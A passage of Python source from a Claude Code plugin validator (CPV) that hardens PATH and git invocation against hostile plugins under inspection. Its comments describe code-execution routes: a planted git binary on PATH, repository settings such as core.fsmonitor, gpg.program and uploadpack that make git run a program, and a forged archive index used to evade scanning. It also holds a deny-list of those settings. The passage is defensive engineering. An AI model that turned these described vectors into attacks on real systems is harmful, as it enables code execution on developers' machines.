    by the OS, not by CPV, so the only way to keep a planted link (``/somewhere/bin/semgrep -> <target>/bin/semgrep``)
    from running is to leave its folder off PATH; the tools that folder holds are then reported missing.
    WHY not the ``.claude-plugin`` marker walk here: measured 2026-12-11 on a developer machine, links in
    ``/opt/homebrew/bin`` and ``~/.local/bin`` point into npm packages and tool checkouts that ship a
    ``.claude-plugin`` folder (jgrep, claude-trace, sanitize-reports), and the marker rule dropped both folders,
    hiding almost every scanner. A link into a marker-only plugin outside the install folders stays OPEN.
    WHY the device filter: a target inside a folder of ``root_ids``/``plugin_ids`` is on that folder device.
    """
    devs = {dev for dev, _ino in root_ids} | {dev for dev, _ino in plugin_ids}
    for real, dev in _link_targets(entry):
        if dev is not None and dev not in devs:
            continue
        if _inside_ids(real, root_ids, cache):
            return "it links into the inspected tree"
        if _inside_ids(real, plugin_ids, cache) and not _inside_ids(real, prefix_ids, cache):
            return "it links into a Claude Code plugin install folder"
    return None


# Every root ever passed to harden_process_path in this process (realpaths, with their marked ancestors): a later
# call keeps them, so the hardening only ever narrows PATH (idempotent, never undone by a call with fewer roots).
_HARDENED_ROOTS: list[str] = []


def _kept_path_entries(raw: str, home_chain: frozenset[str], cache: dict[str, tuple[int, int] | None]) -> list[str]:
    """The entries of PATH value ``raw`` that ``harden_process_path`` keeps (see there for the rules)."""
    root_ids = _ids_of(_HARDENED_ROOTS, cache)
    plugin_ids = _ids_of(_claude_plugin_dirs(), cache)
    prefix_ids = _own_venv_ids(cache)
    kept: list[str] = []
    for entry in raw.split(os.pathsep):
        if not entry or not os.path.isabs(entry):
            continue
        real = os.path.realpath(entry)
        # WHY CPV own venv is kept even inside a root: when CPV runs from the target venv (its own checkout at
        # publish time), that target already runs as CPV; dropping it only hides CPV own tools.
        if _inside_ids(real, prefix_ids, cache):
            kept.append(entry)
            continue
        if _inside_ids(real, root_ids, cache) or _in_claude_plugin(real, plugin_ids, prefix_ids, home_chain, cache):
            continue
        reason = _folder_links_into(entry, root_ids, plugin_ids, prefix_ids, cache)
        if reason is not None:
            # One stderr line per dropped folder: otherwise the user only reads "<tool> not found" for every tool
            # that folder holds.
            print(f"CPV warning: PATH folder {entry} left out: {reason}", file=sys.stderr)
            continue
        kept.append(entry)
    return kept


def harden_process_path(roots: Sequence[str | os.PathLike[str]] = ()) -> str:
    """Narrow CPV's own PATH so a bare program name can only resolve to a folder outside every inspected tree.

    lane-534 / TRDD-HD4ANIV5. CPV starts scanners and helpers by bare name (``semgrep``, ``gh``, ``curl``). The OS
    looks such a name up on the PARENT PATH (Windows ``CreateProcess`` ignores a child env PATH), so the parent
    PATH itself is rewritten. Dropped: empty and relative entries (they mean the cwd, which can be the target);
    entries inside a Claude Code plugin folder or below a ``.claude-plugin`` marker (``_in_claude_plugin``);
    entries inside any root passed in this process or a marked ancestor of it (``_scan_tool_bound``); and folders
    holding a symlink into such a root (``_folder_links_into``). Also sets ``NoDefaultCurrentDirectoryInExePath``
    so Windows does not search the cwd for a bare name. Called at import of this module with no roots, and by
    every entry point with its target as soon as the target is known. Returns the new PATH.
    """
    os.environ["NoDefaultCurrentDirectoryInExePath"] = "1"
    home_chain = _home_chain()
    for real in _scan_tool_bound(roots, home_chain):
        if real not in _HARDENED_ROOTS:
            _HARDENED_ROOTS.append(real)
    # WHY an unset PATH becomes os.defpath here: the OS would search os.defpath, which on Windows starts with ".".
    raw = os.environ.get("PATH", os.defpath)
    cache: dict[str, tuple[int, int] | None] = {}
    # WHY never an empty PATH: an empty PATH value is ONE empty entry, which execvp and os.get_exec_path read as the
    # cwd (measured: a planted ./git ran). With nothing kept, the system default folders (os.defpath, filtered by
    # the same rules) stand in; a PATH naming a non-folder instead made spawns fail with NotADirectoryError, which
    # callers that catch FileNotFoundError do not expect.
    kept = _kept_path_entries(raw, home_chain, cache) or _kept_path_entries(os.defpath, home_chain, cache)
    hardened = os.pathsep.join(kept) if kept else os.devnull
    if hardened != raw:
        os.environ["PATH"] = hardened
    return hardened


def _absolute_path_entries() -> list[str]:
    return [e for e in os.environ.get("PATH", "").split(os.pathsep) if e and os.path.isabs(e)]


def _in_cwd_off_path(found: str, cache: dict[str, tuple[int, int] | None]) -> bool:
    """True when ``found`` sits in the cwd itself and the cwd is not one of the absolute PATH folders."""
    try:
        cwd_id = _stat_id(os.getcwd(), cache)
    except OSError:
        return False
    if cwd_id is None or _stat_id(os.path.dirname(os.path.abspath(found)), cache) != cwd_id:
        return False
    return cwd_id not in _ids_of(_absolute_path_entries(), cache)


def program_may_run(found: str) -> bool:
    """False when the program file ``found`` (a lookup result) must not run while a target is inspected.

    Refused: a file in the cwd itself when the cwd is not one of the PATH folders (Windows Python before 3.12
    searches the cwd first, whatever PATH says), a file inside a root passed to ``harden_process_path`` or a marked
    ancestor of it (by realpath, so a link into the tree counts), or inside a Claude Code plugin folder. A file
    inside CPV own venv is allowed.
    """
    cache: dict[str, tuple[int, int] | None] = {}
    if _in_cwd_off_path(found, cache):
        return False
    real = os.path.realpath(found)
    prefix_ids = _own_venv_ids(cache)
    if _inside_ids(real, prefix_ids, cache):
        return True
    if _inside_ids(real, _ids_of(_HARDENED_ROOTS, cache), cache):
        return False
    return not _in_claude_plugin(real, _ids_of(_claude_plugin_dirs(), cache), prefix_ids, _home_chain(), cache)


def safe_which(name: str) -> str | None:
    """The copy of ``name`` a bare-name spawn would start, when ``program_may_run`` accepts it; else None.

    lane-534 / TRDD-HD4ANIV5. When the first hit is a copy in the cwd that is not a PATH folder (Windows Python
    before 3.12 returns it first, whatever PATH says), the lookup goes on through the PATH folders: the OS skips
    the cwd for a bare name (``NoDefaultCurrentDirectoryInExePath``), so it starts that later copy. Any other
    refused first hit gives None: it IS the copy a bare-name spawn would start, so a later safe copy must not be
    reported as available. WHY ``shutil.which``: test suites replace it module-wide.
    """
    import shutil  # noqa: PLC0415

    found = shutil.which(name)
    if not found:
        return None
    if program_may_run(found):
        return found
    if not _in_cwd_off_path(found, {}):
        return None
    for entry in _absolute_path_entries():
        cand = shutil.which(name, path=entry)
        if cand and program_may_run(cand):
            return cand
    return None


# WHY at import (lane-534 / TRDD-HD4ANIV5): every CPV process that imports this module starts its programs from a
# PATH without empty/relative entries and without Claude Code plugin folders, before any entry point knows its
# target; each entry point then calls harden_process_path(<target>) to drop the target tree as well.
harden_process_path()


# WHY literal install locations (lane-534 / TRDD-HD4ANIV5, 2026-12-11): every PATH-based lookup left a case where a
# git planted in the inspected tree ran (a marked ancestor at HOME with no other git; a target with no .git or
# .claude-plugin at its root, validated through a subfolder). git is now chosen ONLY from these constants, never
# from PATH, HOME, the environment or an argument. Order: package-manager installs first, so on macOS the
# /usr/bin/git xcrun shim (which opens an install dialog when the developer tools are missing) comes after them.
if os.name == "nt":
    _GIT_LOCATIONS: tuple[str, ...] = (
        r"C:\Program Files\Git\cmd\git.exe",
        r"C:\Program Files\Git\bin\git.exe",
        r"C:\Program Files\Git\mingw64\bin\git.exe",
        r"C:\Program Files (x86)\Git\cmd\git.exe",
        r"C:\Program Files (x86)\Git\bin\git.exe",
    )
else:
    _GIT_LOCATIONS = (
        "/opt/homebrew/bin/git",
        "/usr/local/bin/git",
        "/opt/local/bin/git",
        "/usr/bin/git",
        "/bin/git",
        "/home/linuxbrew/.linuxbrew/bin/git",
        "/run/current-system/sw/bin/git",
    )
# One stderr line per process when no usable git is found (reset by the conftest pollution fixture).
_GIT_MISSING_WARNED = False


@functools.lru_cache(maxsize=256)
def _git_tree_bound(root_str: str, tree: str | None, lexicals: tuple[str, ...]) -> tuple[str, ...]:
    """The realpaths that make up the inspected tree for ``_git_run``: root, ``tree`` and every marked ancestor.

    ``root_str`` and ``tree`` arrive as realpaths; ``lexicals`` holds the caller spellings (``abspath``) of both,
    because a symlink inside a plugin or marketplace that points outside has a realpath that leaves it, so its
    marked ancestors are walked from the spelling too (tested). A marked ancestor holds ``.claude-plugin`` or
    ``.git``: a caller may pass a subfolder, and the plugin root, a marketplace holding it, or its repository
    root still count as the tree. No ancestor is ever dropped (the old HOME exception let a planted git run).
    """
    roots = [root_str] if tree is None else [root_str, tree]
    bound = list(roots)
    for start in (*roots, *lexicals):
        for found in _marked_ancestors(start, (".claude-plugin", ".git")):
            real_found = os.path.realpath(found)
            if real_found not in bound:
                bound.append(real_found)
    return tuple(bound)


@functools.lru_cache(maxsize=256)
def _resolve_git_outside_tree(
    root_str: str, git_bin: str, tree: str | None, lexicals: tuple[str, ...], locations: tuple[str, ...]
) -> str | None:
    """The git binary for ``_git_run``: an element of ``locations`` (``_GIT_LOCATIONS``) that is outside the tree.

    The returned string is always one of the constants, never ``git_bin``: a pin equal to a constant is only
    tried first. A candidate is skipped when its realpath (by the sandbox inode rule, ``filter_path``) or its
    literal spelling lies inside the tree (``_git_tree_bound``). None: no safe git (callers scan everything).
    WHY memoised: the inode comparison costs milliseconds and some callers run git once per scanned file.
    """
    sandbox = _cpv_lint_sandbox()
    if sandbox is None:
        return None
    bound = _git_tree_bound(root_str, tree, lexicals)
    lexical_bound = (*bound, *lexicals)

    def _outside(cand: str) -> bool:
        # filter_path keeps a one-entry PATH only when its realpath is NOT inside the root; a realpath holding the
        # PATH separator cannot be judged that way and is refused.
        real = os.path.realpath(cand)
        if os.pathsep in real or not all(sandbox.filter_path(real, b) for b in bound):
            return False
        spelled = os.path.normcase(os.path.abspath(cand))
        for b in lexical_bound:
            b_norm = os.path.normcase(b)
            try:
                if os.path.commonpath([spelled, b_norm]) == b_norm:
                    return False
            except ValueError:  # different drives on Windows: not inside
                continue
        return True

    for cand in sorted(locations, key=lambda c: c != git_bin):
        if os.path.isfile(cand) and os.access(cand, os.X_OK) and _outside(cand):
            return cand
    return None


@functools.lru_cache(maxsize=256)
def _git_child_path(root_str: str, tree: str | None, lexicals: tuple[str, ...], path_value: str) -> str | None:
    """The PATH handed to the git child: ``path_value`` without empty, relative or in-tree entries (or None)."""
    sandbox = _cpv_lint_sandbox()
    if sandbox is None:
        return None
    filtered = path_value
    for b in _git_tree_bound(root_str, tree, lexicals):
        filtered = sandbox.filter_path(filtered, b)
    return filtered


def _warn_no_git() -> None:
    """Say once per process, on stderr, that no safe git was found and git-based checks fall back."""
    global _GIT_MISSING_WARNED
    if _GIT_MISSING_WARNED:
        return
    _GIT_MISSING_WARNED = True
    print(
        "CPV warning: no git found at a fixed install location outside the inspected tree; "
        "git-based checks are skipped and every file is scanned",
        file=sys.stderr,
    )


def _git_run(
    root_str: str,
    *args: str,
    timeout: int,
    input: bytes | str | None = None,  # noqa: A002 - mirrors subprocess.run's own name
    git_bin: str = "git",
    tree: str | os.PathLike[str] | None = None,
) -> subprocess.CompletedProcess[bytes] | None:
    """Run git in ``root_str`` with an environment the caller cannot steer.

    Every ``GIT_*`` variable is dropped (GIT_INDEX_FILE, GIT_DIR, GIT_WORK_TREE ...
    would let the environment that launched CPV point it at another index and
    make tracked files look untracked), and ``core.fsmonitor`` is forced off so
    a repo-configured fsmonitor hook is never executed. Returns None on any
    launch failure, and without starting git at all on a tree marked by
    ``distrust_git_in`` (callers then skip nothing).

    TRDD-HD4ANIV5: this is the ONLY way CPV may run git against a plugin under
    validation. A target can carry its own ``.git`` (an archive or a local path,
    not a fresh clone), and the repository's own configuration can make a plain
    ``git`` call run a command (``core.fsmonitor``, ``core.hooksPath`` and the
    pager are the known ones) — so a bare ``subprocess.run(["git", ...])`` on the
    target tree is a code-execution route, not a style choice.

    ``input`` feeds git's stdin as BYTES (``check-attr --stdin``, ``check-ignore
    --stdin``). Output is always bytes: callers that want text decode with
    ``errors="surrogateescape"`` so a non-UTF-8 path survives round-trip.

    ``git_bin`` lets a caller that pinned the git binary at import time (``cc_scope_rules.GIT_BIN``) keep that
    pin, but only when it equals one of the literal ``_GIT_LOCATIONS`` (it is then tried first); any other pin is
    ignored and git is chosen from those constants alone (see ``_resolve_git_outside_tree``). ``tree`` names the
    plugin when ``root_str`` is not inside it (a neutral cwd), so its files are excluded too. git always runs by
    absolute path with the filtered PATH.
    """
    # WHY (TRDD-HD4ANIV5, owner ruling "Ignore it" of 2026-11-29 on TRDD-AQDK6633): a `.git` that arrived inside a
    # downloaded archive is treated as ABSENT. git is never started on a tree `distrust_git_in` marked (the
    # mark is handed to the validator child by --distrust-git and to pool workers by their initializer), so
    # nothing that `.git` configures can run, including config keys this deny-list does not know. Every caller
    # already reads None as "git cannot answer" and then scans everything. Resolving can fail only on an
    # unreadable path; that also gives None (no git), never a git call.
    try:
        if _git_is_distrusted(str(Path(root_str).resolve())):
            return None
    except (OSError, RuntimeError):
        return None
    env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
    # WHY (TRDD-HD4ANIV5, measured git 2.56.1): in a target that declares itself a partial clone
    # (extensions.partialClone) with an object missing, `ls-tree` lazily FETCHED it from the promisor
    # remote, and the target's own remote.<name>.uploadpack command ran. Three layers, each measured
    # alone to stop it on 2.56.1: GIT_NO_LAZY_FETCH (no lazy fetch at all); GIT_ALLOW_PROTOCOL="" (an
    # empty allow-list: no transport, and the variable outranks any protocol.* config the target
    # sets); and the protocol.*.allow=never overrides below for the listed protocols (command-line
    # config outranks the target's own protocol.<name>.allow). No caller needs a transport: every
    # `_git_run` call is a local read (ls-files, check-attr, check-ignore, rev-parse, tag, config,
    # ls-tree, worktree list).
    env["GIT_NO_LAZY_FETCH"] = "1"
    env["GIT_ALLOW_PROTOCOL"] = ""
    no_transport = [
        arg
        for proto in ("", "file.", "ext.", "ssh.", "git.", "http.", "https.")
        for arg in ("-c", f"protocol.{proto}allow=never")
    ]
    # WHY (TRDD-HD4ANIV5, measured git 2.56.1): a target with `tag.sort=signature` and its own
    # gpg.program made `git tag --list` (validate_plugin._git_tags) run that program to grade a signed
    # commit. Overriding `tag.sort` does not help (it is multi-valued: the target value still
    # applies); pointing every signature verifier at `false` does, because the command-line value
    # of these single-valued keys wins over the repository config.
    no_signature_programs = [
        arg
        for key in ("gpg.program", "gpg.openpgp.program", "gpg.x509.program", "gpg.ssh.program")
        for arg in ("-c", f"{key}=false")
    ]
    # WHY (lane-534, measured 2026-12-11, reports/cpv-lane-534/20261211_013516+0100-planted-binary.md): a bare
    # "git" was looked up on the caller PATH, so a plugin bin/ on PATH (Claude Code puts an installed plugin bin/
    # there) or a relative or empty entry with the cwd in the plugin ran a `git` the plugin planted. git is now one
    # of the literal install locations in _GIT_LOCATIONS, checked to live outside the inspected tree; PATH, HOME and
    # the caller never choose it. The child gets the filtered PATH, so nothing git starts by name can come from the
    # tree either. No safe git: None (one stderr warning per process), which every caller reads as "scan all".
    # WHY realpaths in the memo key: a relative root_str names another tree after a cwd change. WHY the lexical
    # spellings as well: a root or tree that is a symlink inside a plugin or marketplace pointing outside has a
    # realpath that leaves it, so the outer root is found only by walking the spelling the caller gave (tested).
    root_real = os.path.realpath(root_str)
    tree_real = None if tree is None else os.path.realpath(os.fspath(tree))
    lexicals = (os.path.abspath(root_str),) if tree is None else (os.path.abspath(root_str), os.path.abspath(tree))
    git_abs = _resolve_git_outside_tree(root_real, git_bin, tree_real, lexicals, _GIT_LOCATIONS)
    child_path = _git_child_path(root_real, tree_real, lexicals, os.environ.get("PATH", os.defpath))
    if git_abs is None or child_path is None:
        _warn_no_git()
        return None
    env["PATH"] = child_path
    try:
        return subprocess.run(
            # --no-pager: the pager is a repository/user-configured program too.
            [git_abs, "--no-pager", "-c", "core.fsmonitor=false", *no_transport, *no_signature_programs,
             "-C", root_str, *args],
            capture_output=True,
            input=input,
            env=env,
            timeout=timeout,
        )
    except (OSError, subprocess.SubprocessError):
        return None


def _git_index_path(root_str: str) -> Path | None:
    """Return the git index path for ``root_str`` (None = not a usable work tree).

    Task G (#237): the repo is accepted only when its top level IS the plugin
    root, or when the plugin root sits inside it AND the plugin manifest
    `.claude-plugin/plugin.json` is tracked there. A plugin dropped inside an
    unrelated repo (whose index knows nothing about the plugin files) would
    otherwise see all its own files as untracked and skip its vendored dirs.
    """
    cached = _GIT_INDEX_PATHS.get(root_str)
    if cached is not None:
        return cached
    if root_str in _GIT_INDEX_NEGATIVE:
        return None
    index = _probe_git_index_path(root_str)
    if index is None:
        _GIT_INDEX_NEGATIVE[root_str] = None
    else:
        _GIT_INDEX_PATHS[root_str] = index
    return index


def _probe_git_index_path(root_str: str) -> Path | None:
    """Uncached body of :func:`_git_index_path` (runs git)."""
    proc = _git_run(root_str, "rev-parse", "--show-toplevel", "--git-path", "index", timeout=30)
    if proc is None or proc.returncode != 0:
        return None
    lines = proc.stdout.decode("utf-8", "surrogateescape").splitlines()
    if len(lines) < 2 or not lines[0] or not lines[1]:
        return None
    try:
        same_root = Path(lines[0]).resolve() == Path(root_str).resolve()
    except OSError:
        return None
    if not same_root:
        chk = _git_run(root_str, "ls-files", "--error-unmatch", "--", ".claude-plugin/plugin.json", timeout=30)
        if chk is None or chk.returncode != 0:
            return None
    out = lines[1]
    return Path(out) if Path(out).is_absolute() else Path(root_str) / out


@functools.lru_cache(maxsize=128)
def _git_tracked_sets(root_str: str, _index_stamp: tuple[int, int]) -> tuple[frozenset[str], frozenset[str]] | None:
    """Return (tracked files, their ancestor dirs) relative to ``root_str``, or None.

    ``_index_stamp`` (index mtime_ns, size) is part of the cache key so a `git add`
    after a first query is seen. ``--recurse-submodules`` lists the files of every
    checked-out submodule (and the gitlink path of an uninitialised one):
    submodule content is installed with the plugin, so it counts as tracked and
    is scanned. Any git failure returns None, which makes ``is_vendored_path``
    skip nothing (fail toward scanning).
    """
    proc = _git_run(root_str, "ls-files", "-z", "--recurse-submodules", timeout=120)
    if proc is None or proc.returncode != 0:
        return None
    files: set[str] = set()
    dirs: set[str] = set()
    for raw in proc.stdout.split(b"\0"):
        if not raw:
            continue
        rel = raw.decode("utf-8", "surrogateescape")
        files.add(rel)
        parts = rel.split("/")
        for i in range(1, len(parts)):
            dirs.add("/".join(parts[:i]))
    return frozenset(files), frozenset(dirs)


def _git_tracked_index(plugin_root: Path) -> tuple[frozenset[str], frozenset[str]] | None:
    """Tracked (files, dirs) for ``plugin_root``; None when it is not a usable work tree."""
    # TRDD-AQDK6633 WHY (scan evasion): callers skip what this set does NOT list, so it is believed only when git
    # proves what ships. An unpacked archive index is attacker-written, and a repository with no commit or no
    # tracked file lists nothing meaningful (owner ruling 2026-11-29): None = skip nothing.
    if git_proves_tree(plugin_root) is None:
        return None
    root_str = str(plugin_root.resolve())
    index = _git_index_path(root_str)
    if index is None:
        return None
    try:
        st = index.stat()
        stamp = (st.st_mtime_ns, st.st_size)
    except OSError:
        # A repo with no index yet (fresh `git init`): nothing is tracked.
        stamp = (0, 0)
    return _git_tracked_sets(root_str, stamp)


# TRDD-AQDK6633: the "real repository" verdict, shared by every scanner that must decide what ships.
@functools.lru_cache(maxsize=128)
def _git_proven_sets(root_str: str, _index_stamp: tuple[int, int]) -> tuple[frozenset[str], frozenset[str]] | None:
    """Tracked (files, dirs) of a REAL repository, or None. Cached by index stamp like ``_git_tracked_sets``.

    TRDD-AQDK6633 WHY: scan evasion. "What git tracks" is evidence of what ships only when the tree is a real
    repository: a usable work tree with a HEAD commit AND at least one tracked file. A bare ``git init``,
    files staged but never committed (index non-empty, no HEAD) and an empty commit all leave nothing proven:
    every untracked-looking file might ship, so the caller must scan everything (same as no git). A stale
    None after a first commit only means more scanning, the safe direction.
    """
    sets = _git_tracked_sets(root_str, _index_stamp)
    if sets is None or not sets[0]:
        return None
    head = _git_run(root_str, "rev-parse", "--verify", "-q", "HEAD", timeout=30)
    if head is None or head.returncode != 0:
        return None
    return sets


_GIT_PROVEN_INDEX: dict[str, Path | None] = {}

# TRDD-AQDK6633: roots whose own `.git` must not be believed (an unpacked archive). Only ever TIGHTENS a scan.
_DISTRUSTED_GIT_ROOTS: set[str] = set()


def distrust_git_in(root: Path) -> None:
    """Treat ``root`` (and everything below it) as a tree git cannot vouch for: ``git_proves_tree`` answers None.

    WHY (scan evasion): a `.git` folder inside an UNPACKED ARCHIVE is attacker-written. It can list any file as
    tracked or ignored, so it proves nothing about what ships; the extracted bytes are the artifact and are
    scanned whole, the `.git` folder included. Nothing in a scanned tree can call this: only the extractor does.
    """
    _DISTRUSTED_GIT_ROOTS.add(str(root.resolve()))


def _git_is_distrusted(root_str: str) -> bool:
    return any(root_str == d or root_str.startswith(d + os.sep) for d in _DISTRUSTED_GIT_ROOTS)


def git_is_distrusted(root: Path) -> bool:
    """True iff ``distrust_git_in`` marked ``root`` or a folder above it (in this process)."""
    return _git_is_distrusted(str(root.resolve()))


def distrusted_git_roots() -> tuple[str, ...]:
    """Every marked root, to hand to a spawned worker: a new interpreter starts with an empty set."""
    return tuple(sorted(_DISTRUSTED_GIT_ROOTS))


def restore_distrusted_git_roots(roots: tuple[str, ...]) -> None:
    """Worker-side half of ``distrusted_git_roots``. Only ever adds marks, so it can only tighten a scan."""
    _DISTRUSTED_GIT_ROOTS.update(roots)


def _git_proven_index_path(root_str: str) -> Path | None:
    """Index path of the work tree holding ``root_str`` (None = no usable work tree). Cached, negatives too.

    TRDD-AQDK6633: unlike ``_git_index_path`` there is no "plugin manifest must be tracked" gate: ``_git_proven_sets``
    lists only what git tracks UNDER ``root_str`` (cwd-relative ``ls-files``), so a plugin whose files are untracked
    inside an unrelated repo yields an empty set, i.e. nothing proven. A stale None only means more scanning.
    """
    if root_str in _GIT_PROVEN_INDEX:
        return _GIT_PROVEN_INDEX[root_str]
    index: Path | None = None
    proc = _git_run(root_str, "rev-parse", "--git-path", "index", timeout=30)
    if proc is not None and proc.returncode == 0:
        out = proc.stdout.decode("utf-8", "surrogateescape").strip()
        if out:
            index = Path(out) if Path(out).is_absolute() else Path(root_str) / out
    _GIT_PROVEN_INDEX[root_str] = index
    return index


def git_proves_tree(plugin_root: Path) -> tuple[frozenset[str], frozenset[str]] | None:
    """Tracked (files, dirs) when git PROVES what ships (see ``_git_proven_sets``), else None (scan everything)."""
    root_str = str(plugin_root.resolve())
    if _git_is_distrusted(root_str):
        return None
    index = _git_proven_index_path(root_str)
    if index is None:
        return None
    try:
        st = index.stat()
        stamp = (st.st_mtime_ns, st.st_size)
    except OSError:
        return None
    return _git_proven_sets(root_str, stamp)


def is_untracked_in_proven_repo(rel_path: Path | str, plugin_root: Path) -> bool:
    """True only when git PROVES what ships (``git_proves_tree``) AND ``rel_path`` holds no tracked content.

    TRDD-AQDK6633 WHY: a NAME skip (vendor/, node_modules/, dist/, .git ...) may drop only content that provably
    does not ship. A tracked file ships whatever its folder is called, and with no usable repository (no git, no
    commit, nothing tracked) nothing is proven untracked, so nothing may be skipped by name: scan evasion.
    Absolute and `..` paths are never untracked (fail toward scanning).
    """
    rel = Path(rel_path) if not isinstance(rel_path, Path) else rel_path
    if rel.is_absolute() or ".." in rel.parts:
        return False
    proven = git_proves_tree(plugin_root)
    if proven is None:
        return False
    rel_str = rel.as_posix().rstrip("/")
    while rel_str.startswith("./"):
        rel_str = rel_str[2:]
    files, dirs = proven
    return rel_str not in files and rel_str not in dirs


# Task G item 4 (issue #237, owner policy "in no case an user should be able to
# customize the validation rules"): keys a scanned plugin may still carry in its
# plugin.json `cpv` block but that CPV no longer honors. Each one present gets a
# visible WARNING so a stale key is noticed and an attempt to use one leaves a
# trail in the report. Defined here, inside CPV, never extended by the plugin.
INERT_CPV_KEYS: tuple[tuple[str, ...], ...] = (
    ("exclude_paths",),
    ("allow_root_dirs",),
    ("allow_orchestrator_traversal",),
    # canon: the ship-only-binary canon was reversed (owner src/ ruling 2026-11-28,
    # TRDD-NFKQ65E1) — src/ is tracked source, so a stale `cpv.canon` key opts into or out of
    # nothing. It must stay inert: never relax any rule.
    ("canon",),
    ("strip", "allowed_submodule_urls"),
    ("strip", "require_url_allowlist"),
    # TRDD-EC13BT9R (issue #299 B2/C1): a plugin opted its skillaudit
    # CRITICAL/MAJOR findings down to advisory, so its publish passed on
    # findings CPV still considers blocking. CPV rules cannot be changed by
    # the scanned plugin (owner policy), so the key is inert and warned about.
    ("skillaudit_advisory",),
)


def inert_cpv_keys_present(plugin_root: Path) -> list[str]:
    """Return the dotted names (without the ``cpv.`` prefix) of inert keys the plugin declares."""
    cfg = load_cpv_config(plugin_root)
    present: list[str] = []
    for key_path in INERT_CPV_KEYS:
        node: object = cfg
        for part in key_path:
            if not isinstance(node, dict) or part not in node:
                break
            node = node[part]
        else:
            present.append(".".join(key_path))
    return present


def warn_inert_cpv_keys(plugin_root: Path, report: ValidationReport) -> None:
    """Emit ONE WARNING per inert ``cpv.*`` key declared in the scanned plugin.json."""
    for dotted in inert_cpv_keys_present(plugin_root):
        report.warning(
            f"cpv.{dotted} is ignored: CPV rules cannot be changed by the scanned plugin (owner policy)",
            ".claude-plugin/plugin.json",
        )


def is_vendored_path(rel_path: Path | str, plugin_root: Path) -> bool:
    """True if a path is UNTRACKED content under a CPV-defined vendored dir name.

    Task G (issues #237 / #257, owner policy "everything that is git tracked must
    be scanned, no exceptions"):
      * ``rel_path`` is relative to ``plugin_root``. An absolute path, or one with
        a `..` part, is never vendored: it cannot be checked against the tracked
        set, so it is scanned (fail toward flagging).
      * Only content git does NOT track (``git ls-files --recurse-submodules``)
        may be skipped, and only when a path part is in VENDORED_DIR_NAMES
        (external/, vendor/, node_modules/, ...). A tracked file, or a directory
        holding any tracked file, is never vendored.
      * A `.gitmodules` entry alone skips nothing: checked-out submodule content
        is installed with the plugin and is listed as tracked.
      * A root that is not its own git work tree (see ``_git_index_path``), or
        where git fails, skips NOTHING: CPV cannot prove a file is untracked.
      * A plugin-declared `cpv.exclude_paths` is NOT honored: the scanned plugin
        must not choose which of its own files CPV skips.
    """
    rel = Path(rel_path) if not isinstance(rel_path, Path) else rel_path
    if rel.is_absolute() or ".." in rel.parts:
        return False
    tracked = _git_tracked_index(plugin_root)
    if tracked is None:
        return False
    rel_str = rel.as_posix().rstrip("/")
    while rel_str.startswith("./"):
        rel_str = rel_str[2:]
    files, dirs = tracked
    if rel_str in files or rel_str in dirs:
        return False
    return any(part in VENDORED_DIR_NAMES for part in rel.parts)


def is_untracked_in_git(rel_path: Path | str, plugin_root: Path) -> bool:
    """True only when ``plugin_root`` is a usable git work tree AND ``rel_path``
    (a file, or a directory) holds no tracked content.

    Task G (4a): a plugin-controlled file such as `.gitignore` may only excuse
    content that provably does not ship. Absolute or `..` paths, a non-git tree
    and any git failure all return False (the content is treated as shipped).
    """
    rel = Path(rel_path) if not isinstance(rel_path, Path) else rel_path
    if rel.is_absolute() or ".." in rel.parts:
        return False
    tracked = _git_tracked_index(plugin_root)
    if tracked is None:
        return False
    rel_str = rel.as_posix().rstrip("/")
    while rel_str.startswith("./"):
        rel_str = rel_str[2:]
    files, dirs = tracked
    return rel_str not in files and rel_str not in dirs


def _is_vendored_root_dir(dirname: str, plugin_root: Path) -> bool:
    """True when a plugin ROOT dir is exempt from the non-standard-dir check only.

    Task G round 3 (coordinator Q2): the root-dir check keeps its prior exemption
    for a CPV-defined VENDORED_DIR_NAMES dir, or for a dir the git INDEX records
    as a submodule gitlink (mode 160000). The .gitmodules text is never consulted:
    it is plugin-written and proves nothing. This exemption is for that one call
    site only; content under these dirs is still scanned everywhere else because
    is_vendored_path stays tracked-only.
    """
    if dirname in VENDORED_DIR_NAMES:
        return True
    # TRDD-AQDK6633: a gitlink in an unpacked archive index is forged at will, and one in a repository with no
    # commit proves nothing, so neither exempts a directory.
    if git_proves_tree(plugin_root) is None:
        return False
    root_str = str(plugin_root)
    if _git_index_path(root_str) is None:
        return False
    proc = _git_run(root_str, "ls-files", "-s", "-z", "--", dirname, timeout=30)
    if proc is None or proc.returncode != 0:
        return False
    for entry in proc.stdout.decode("utf-8", "surrogateescape").split("\0"):
        meta, _, path_part = entry.partition("\t")
        if path_part == dirname and meta.split(" ", 1)[0] == "160000":
            return True
    return False


def _enclosing_plugin_root(start: Path) -> Path | None:
    """Nearest ancestor (or ``start`` itself) holding `.claude-plugin/plugin.json`."""
    try:
        cur = start.resolve()
    except OSError:
        return None
    for cand in (cur, *cur.parents):
        if (cand / ".claude-plugin" / "plugin.json").is_file():
            return cand
    return None


def _ref_is_vendored(ref: str, base_dir: Path) -> bool:
    """is_vendored_path for a reference written relative to ``base_dir``.

    The reference is re-anchored on the enclosing plugin root so the tracked set
    and the path agree (task G 4d). Absolute or `..` references, and a base_dir
    outside any plugin, are never vendored (fail toward scanning).
    """
    ref_path = Path(ref)
    if ref_path.is_absolute() or ".." in ref_path.parts:
        return False
    root = _enclosing_plugin_root(base_dir)
    if root is None:
        return False
    try:
        rel = (base_dir.resolve() / ref_path).relative_to(root)
    except (ValueError, OSError):
        return False
    return is_vendored_path(rel, root)


def is_npm_package_shape(text: str) -> bool:
    """True if the string looks like an npm package id, NOT a filesystem path.

    Issue #16 category C: skip strings like `@google/design.md`,
    `react@18.3.1`, `diagram-ir/1.0` from backtick-to-link conversions.
    """
    return bool(_NPM_SHAPE_RE.match(text.strip()))


def is_orchestrator_skill(skill_name: str, skills_root: Path, threshold: int = 3) -> bool:
    """True if `skill_name` is referenced by ≥`threshold` sibling skills via `../`.

    Issue #16 category A: when an orchestrator skill owns shared rules
    that ≥3 sibling skills reference via parent-traversal, the
    `../<orchestrator>/` references should be downgraded from MAJOR to MINOR
    (or skipped entirely) — they are intentional architectural shared-library
    references, not portability bugs.

    The detection is lightweight: scan every sibling SKILL.md once, count
    references to `../<skill_name>/`, return True if the count is ≥threshold.
    """
    if not skills_root.is_dir():
        return False
    target_marker = f"../{skill_name}/"
    consumer_count = 0
    for sibling in skills_root.iterdir():
        if not sibling.is_dir() or sibling.name == skill_name:
            continue
        skill_md = sibling / "SKILL.md"
        if not skill_md.is_file():
            continue
        try:
            text = skill_md.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
